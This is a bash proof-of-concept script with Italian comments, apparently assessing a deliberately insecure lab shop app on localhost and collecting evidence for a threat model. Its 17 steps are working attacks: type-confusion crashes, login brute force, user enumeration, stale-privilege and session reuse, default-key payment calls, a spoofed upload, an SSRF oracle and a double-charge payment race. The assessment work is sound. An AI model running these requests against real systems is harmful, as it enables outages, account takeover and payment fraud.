#!/usr/bin/env bash
# PoC manuali contro la baseline ShopLab (v1-insecure).
# Uso: bash poc/run_poc.sh   (dalla root del progetto; avvia/riavvia da solo il server)
# Output: docs/evidence/poc_results.txt
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
APP="$ROOT/app"
LOG="$ROOT/docs/evidence/poc_server.log"
B="http://localhost:3000"
TMP="$(mktemp -d)"

up()    { curl -s -m 2 -o /dev/null "$B/" ; }
start() { (cd "$APP" && node app.js >> "$LOG" 2>&1 &); for _ in $(seq 20); do up && return; sleep 0.3; done; }
ensure(){ up || { echo "   [server giù -> riavvio]"; start; }; }
login() { curl -s -c "$TMP/$1" -b "$TMP/$1" -o /dev/null -d "email=$2&password=$3" "$B/login"; }
avg_ms(){ awk '{s+=$1} END {printf "%.1f ms", s/NR*1000}'; }

: > "$LOG"
cd "$APP" && rm -f data/*.db* data/*.sqlite* && cd "$ROOT"
start

echo "### PoC-01 DoS: type confusion su /api/login (JSON)"
curl -s -m 3 -o /dev/null -H 'Content-Type: application/json' -d '{"email":1,"password":"x"}' "$B/api/login"
sleep 0.5; up && echo "   server VIVO" || echo "   server CRASHATO (1 richiesta non autenticata)"; ensure

echo "### PoC-02 DoS: type confusion su /login (form, password[a]=1)"
curl -s -m 3 -o /dev/null -d "email=mario@shoplab.local&password[a]=1" "$B/login"
sleep 0.5; up && echo "   server VIVO" || echo "   server CRASHATO"; ensure

echo "### PoC-03 DoS: type confusion su /reset-password (token valido del proprio account)"
curl -s -o /dev/null -d "email=giulia@shoplab.local" "$B/forgot-password"; sleep 0.3
T3=$(grep -oE 'reset-password\?token=[a-f0-9]+' "$LOG" | tail -1 | cut -d= -f2)
curl -s -m 3 -o /dev/null -d "token=$T3&password[a]=1" "$B/reset-password"
sleep 0.5; up && echo "   server VIVO" || echo "   server CRASHATO"; ensure

echo "### PoC-04 Brute force: 40 login errati su /api/login"
for i in $(seq 40); do curl -s -o /dev/null -w "%{http_code} " -H 'Content-Type: application/json' \
  -d "{\"email\":\"mario@shoplab.local\",\"password\":\"w$i\"}" "$B/api/login"; done; echo
echo "   (nessun 429 / lockout)"

echo "### PoC-05 User enumeration via timing (/login, media 15 richieste)"
for e in mario@shoplab.local nobody@nowhere.it; do
  printf "   %-22s " "$e"; for i in $(seq 15); do curl -s -o /dev/null -w "%{time_total}\n" -d "email=$e&password=wrong" "$B/login"; done | avg_ms; echo
done

echo "### PoC-06 User enumeration via messaggio di registrazione"
curl -s -c "$TMP/r" -b "$TMP/r" -o /dev/null -d "username=nuovo1&email=mario@shoplab.local&password=Password1" "$B/register"
curl -s -b "$TMP/r" "$B/register" | grep -o 'notice">[^<]*' | sed 's/notice">/   messaggio: /'

echo "### PoC-07 Privilegio stantio: admin declassato mantiene /admin"
login A admin@shoplab.local 'Admin123!'
curl -s -b "$TMP/A" -o /dev/null -d "role=admin" "$B/admin/users/2/role"
login M mario@shoplab.local 'User123!'
curl -s -b "$TMP/A" -o /dev/null -d "role=user" "$B/admin/users/2/role"
curl -s -b "$TMP/M" -o /dev/null -w "   mario (ora 'user') GET /admin -> %{http_code}\n" "$B/admin"

echo "### PoC-08 Sessione web non invalidata dopo reset password"
login G giulia@shoplab.local 'User123!'
curl -s -o /dev/null -d "email=giulia@shoplab.local" "$B/forgot-password"; sleep 0.3
TOK=$(grep -oE 'reset-password\?token=[a-f0-9]+' "$LOG" | tail -1 | cut -d= -f2)
curl -s -o /dev/null -w "   reset password -> %{http_code}\n" -d "token=$TOK&password=NuovaPass99" "$B/reset-password"
curl -s -b "$TMP/G" -o /dev/null -w "   vecchia sessione GET /profile -> %{http_code} (200 = ancora valida)\n" "$B/profile"

echo "### PoC-09 Token API: validità 30 giorni, nessun endpoint di revoca/logout"
curl -s -H 'Content-Type: application/json' -d '{"email":"mario@shoplab.local","password":"User123!"}' "$B/api/login" | grep -oE '"expires_in":[0-9]+' | sed 's/^/   /'
curl -s -o /dev/null -w "   POST /api/logout -> %{http_code}\n" -X POST "$B/api/logout"

echo "### PoC-10 Segreti/credenziali di default (fallback hardcoded)"
grep -nE "\|\| '(shoplab-development-(secret|key)|Admin123!)'" "$APP/app.js" "$APP/payment.js" "$APP/database.js" | sed 's/^/   /'
curl -s -o /dev/null -w "   mock payments con chiave di default -> %{http_code}\n" -H 'Authorization: Bearer shoplab-development-key' \
  -H 'Content-Type: application/json' -d '{"amount":1,"currency":"EUR","orderId":1,"customerEmail":"a@b.c"}' "$B/mock-payments/charges"

echo "### PoC-11 Header di sicurezza assenti / fingerprinting"
curl -s -D - -o /dev/null "$B/" > "$TMP/h"
for h in Content-Security-Policy X-Frame-Options Strict-Transport-Security X-Content-Type-Options; do
  grep -qi "^$h" "$TMP/h" && echo "   $h: presente" || echo "   $h: ASSENTE"; done
grep -i "^x-powered-by" "$TMP/h" | sed 's/^/   /'

echo "### PoC-12 Upload: contenuto non verificato (testo con MIME image/png accettato)"
cat > "$TMP/up.mjs" <<'EOF'
const B='http://localhost:3000';
const l=await fetch(B+'/login',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded'},body:'email=mario@shoplab.local&password=User123!',redirect:'manual'});
const cookie=l.headers.get('set-cookie').split(';')[0];
const fd=new FormData();
fd.set('bio','poc');
fd.set('avatar',new Blob([Buffer.from('SHOPLAB-POC: file di testo, non una immagine')],{type:'image/png'}),'a.png');
const up=await fetch(B+'/profile',{method:'POST',headers:{cookie},body:fd,redirect:'manual'});
const prof=await (await fetch(B+'/profile',{headers:{cookie}})).text();
const m=prof.match(/\/uploads\/[^"]+/);
if(!m){console.log('   upload non salvato');process.exit(0);}
const f=await fetch(B+m[0]);
console.log('   salvato:',m[0]);
console.log('   content-type servito:',f.headers.get('content-type'),'| corpo:',(await f.text()).slice(0,45));
EOF
node "$TMP/up.mjs"

echo "### PoC-13 Information disclosure nei messaggi d'errore (oracolo SSRF)"
login M2 mario@shoplab.local 'User123!'
for u in http://127.0.0.1:3000/ http://10.0.0.1/ http://nonexistent.invalid/; do
  curl -s -b "$TMP/M2" -c "$TMP/M2" -o /dev/null -F "bio=x" -F "avatar_url=$u" "$B/profile"
  printf "   %-28s -> " "$u"; curl -s -b "$TMP/M2" -c "$TMP/M2" "$B/profile" | grep -o 'notice">[^<]*' | sed 's/notice">//'
done

echo "### PoC-14 SSRF via DNS rebinding (TOCTOU tra dns.lookup e fetch)"
echo "   host 7f000001.08080808.rbndr.us alterna 127.0.0.1 / 8.8.8.8: vedi analisi nel THREAT_MODEL"

echo "### PoC-15 Rate limiting assente su /forgot-password (spam di token)"
for i in $(seq 20); do curl -s -o /dev/null -w "%{http_code} " -d "email=mario@shoplab.local" "$B/forgot-password"; done; echo
echo "   token generati nel log: $(grep -c 'reset-password?token=' "$LOG")"

echo "### PoC-16 Race condition sul pagamento: 10 richieste concorrenti sullo stesso ordine"
cat > "$TMP/race.mjs" <<'EOF'
const B='http://localhost:3000';
const l=await fetch(B+'/login',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded'},body:'email=mario@shoplab.local&password=User123!',redirect:'manual'});
const cookie=l.headers.get('set-cookie').split(';')[0];
const o=await fetch(B+'/orders',{method:'POST',headers:{cookie,'content-type':'application/x-www-form-urlencoded'},body:'product_id=1&quantity=1',redirect:'manual'});
const id=o.headers.get('location').split('/').pop();
await Promise.all(Array.from({length:10},()=>fetch(B+`/orders/${id}/pay`,{method:'POST',headers:{cookie},redirect:'manual'})));
console.log('   ordine #'+id+': 10 richieste di pagamento inviate in parallelo');
EOF
BEFORE=$(grep -c "Disponibilità o stato ordine modificati" "$LOG")
node "$TMP/race.mjs"; sleep 1
AFTER=$(grep -c "Disponibilità o stato ordine modificati" "$LOG")
echo "   addebiti eseguiti presso il provider ma scartati dalla transazione: $((AFTER-BEFORE)) (doppio addebito)"

echo "### PoC-17 DoS: type confusion su /register (username[a]=1)"
curl -s -m 3 -o /dev/null -d "username[a]=1&email=x@y.it&password=Password1" "$B/register"
sleep 0.5; up && echo "   server VIVO" || echo "   server CRASHATO"; ensure

powershell -NoProfile -Command "Get-CimInstance Win32_Process -Filter \"Name='node.exe'\" | Where-Object { \$_.CommandLine -like '*app.js*' } | ForEach-Object { Stop-Process -Id \$_.ProcessId -Force }" 2>/dev/null || pkill -f "node app.js" 2>/dev/null || true
